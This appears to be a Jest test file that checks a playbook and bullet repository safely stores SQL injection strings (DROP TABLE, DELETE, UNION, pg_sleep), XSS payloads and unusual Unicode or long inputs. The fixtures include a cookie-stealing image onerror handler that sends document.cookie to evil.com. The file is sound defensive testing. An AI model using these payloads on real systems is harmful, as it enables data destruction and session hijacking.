/**
 * Security and SQL Injection Tests
 * Tests that the application safely handles malicious inputs
 */

import { describe, it, expect, beforeEach } from '@jest/globals';
import { playbookRepository } from '../../src/services/repositories/PlaybookRepository.js';
import { bulletRepository } from '../../src/services/repositories/BulletRepository.js';
import { db, isDbAvailable } from '../setup.js';
import { randomUUID } from 'crypto';

describe('Security and SQL Injection Tests', () => {
  // Helper function to conditionally run tests based on DB availability
  const testIf = (name: string, fn: () => Promise<void>) => {
    it(name, async () => {
      if (!isDbAvailable()) {
        console.log(`Skipping test "${name}" - database not available`);
        return;
      }
      await fn();
    });
  };

  let testPlaybookId: string;

  beforeEach(async () => {
    if (!isDbAvailable()) return;

    const playbook = await playbookRepository.create(
      'Test Playbook',
      'For security tests'
    );
    testPlaybookId = playbook.id;
  });

  describe('SQL Injection Protection', () => {
    testIf('should safely handle SQL injection in bullet content', async () => {
      const maliciousContent = "'; DROP TABLE bullets; --";

      // Create bullet with SQL injection attempt
      const bullet = await bulletRepository.create(
        testPlaybookId,
        maliciousContent
      );

      // Verify content was safely stored
      expect(bullet.content).toBe(maliciousContent);

      // Verify table still exists and bullet is retrievable
      const retrieved = await bulletRepository.findById(bullet.id);
      expect(retrieved).not.toBeNull();
      expect(retrieved?.content).toBe(maliciousContent);

      // Verify table wasn't dropped
      const allBullets =
        await bulletRepository.findByPlaybookId(testPlaybookId);
      expect(allBullets).toHaveLength(1);
    });

    testIf('should safely handle SQL injection in playbook name', async () => {
      const maliciousName = "'; DELETE FROM playbooks WHERE '1'='1";

      const playbook = await playbookRepository.create(
        maliciousName,
        'Test description'
      );

      expect(playbook.name).toBe(maliciousName);

      // Verify playbook wasn't deleted and others weren't affected
      const retrieved = await playbookRepository.findById(playbook.id);
      expect(retrieved).not.toBeNull();

      // Verify other playbooks still exist
      const allPlaybooks = await playbookRepository.findAll();
      expect(allPlaybooks.length).toBeGreaterThan(0);
    });

    testIf('should safely handle UNION-based SQL injection', async () => {
      const maliciousContent =
        "' UNION SELECT id, user_id, created_at, modified_at, 'hacked' as name FROM playbooks --";

      const bullet = await bulletRepository.create(
        testPlaybookId,
        maliciousContent
      );

      expect(bullet.content).toBe(maliciousContent);

      // Verify only legitimate bullets are returned
      const bullets = await bulletRepository.findByPlaybookId(testPlaybookId);
      expect(bullets).toHaveLength(1);
      expect(bullets[0].content).toBe(maliciousContent);
    });

    testIf('should safely handle time-based SQL injection', async () => {
      const maliciousContent =
        "'; SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--";

      const startTime = Date.now();
      const bullet = await bulletRepository.create(
        testPlaybookId,
        maliciousContent
      );
      const duration = Date.now() - startTime;

      expect(bullet.content).toBe(maliciousContent);
      // Should complete quickly, not sleep for 10 seconds
      expect(duration).toBeLessThan(2000);
    });
  });

  describe('XSS Protection', () => {
    testIf('should safely store XSS payloads in bullet content', async () => {
      const xssPayload = '<script>alert("XSS")</script>';

      const bullet = await bulletRepository.create(testPlaybookId, xssPayload);

      expect(bullet.content).toBe(xssPayload);

      const retrieved = await bulletRepository.findById(bullet.id);
      expect(retrieved?.content).toBe(xssPayload);
    });

    testIf('should safely store complex XSS payloads', async () => {
      const complexXSS =
        '<img src=x onerror="fetch(\'http://evil.com?cookie=\'+document.cookie)">';

      const bullet = await bulletRepository.create(testPlaybookId, complexXSS);

      expect(bullet.content).toBe(complexXSS);

      const retrieved = await bulletRepository.findById(bullet.id);
      expect(retrieved?.content).toBe(complexXSS);
    });
  });

  describe('Special Characters and Unicode', () => {
    testIf('should handle emojis in bullet content', async () => {
      const emojiContent = 'Test bullet with emojis 🚀 🎉 👍 💯 ✨';

      const bullet = await bulletRepository.create(
        testPlaybookId,
        emojiContent
      );

      expect(bullet.content).toBe(emojiContent);

      const retrieved = await bulletRepository.findById(bullet.id);
      expect(retrieved?.content).toBe(emojiContent);
    });

    testIf(
      'should handle unicode characters from multiple languages',
      async () => {
        const unicodeContent =
          'English, 中文, 日本語, 한국어, العربية, עברית, Русский';

        const bullet = await bulletRepository.create(
          testPlaybookId,
          unicodeContent
        );

        expect(bullet.content).toBe(unicodeContent);

        const retrieved = await bulletRepository.findById(bullet.id);
        expect(retrieved?.content).toBe(unicodeContent);
      }
    );

    testIf('should handle very long bullet content (100KB)', async () => {
      // Create a 100KB string
      const longContent = 'A'.repeat(100000);

      const bullet = await bulletRepository.create(testPlaybookId, longContent);

      expect(bullet.content).toBe(longContent);
      expect(bullet.content.length).toBe(100000);

      const retrieved = await bulletRepository.findById(bullet.id);
      expect(retrieved?.content.length).toBe(100000);
    });
  });
});
